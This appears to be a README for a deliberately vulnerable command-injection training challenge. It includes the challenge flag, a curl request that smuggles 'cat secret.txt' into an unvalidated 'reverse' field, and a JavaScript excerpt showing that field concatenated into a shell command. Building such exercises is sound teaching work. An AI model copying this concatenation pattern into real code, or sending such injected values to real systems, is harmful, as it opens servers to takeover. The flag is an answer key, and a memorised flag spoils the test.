# Command Injection — Hard

**Category:** 06-injection
**Flag:** `FLAG{command_injection_hard_ok}`

## Objective

`host` is now validated against a strict allowlist — letters, digits,
dots, hyphens only. A newer "reverse lookup" option sits right next to
it.

## Run

```bash
./run.sh   # port 14303
```

## Curl

```bash
curl -s -X POST http://localhost:14303/api/lookup \
  -H 'Content-Type: application/json' \
  -d '{"host":"localhost","reverse":"localhost; cat secret.txt"}'
```

## The Bug

```js
if (!/^[a-zA-Z0-9.\-]+$/.test(host)) return res.status(400)...;   // ✅ genuinely safe
if (reverse) command += ` && getent hosts ${reverse}`;             // 🚨 reverse: zero validation
```

`host` is airtight — an allowlist, not a denylist, closes every
metacharacter trick at once. The newer `reverse` field sits right next
to it, concatenated the exact same way `host` used to be, and nobody
carried the validation over when the feature was added.
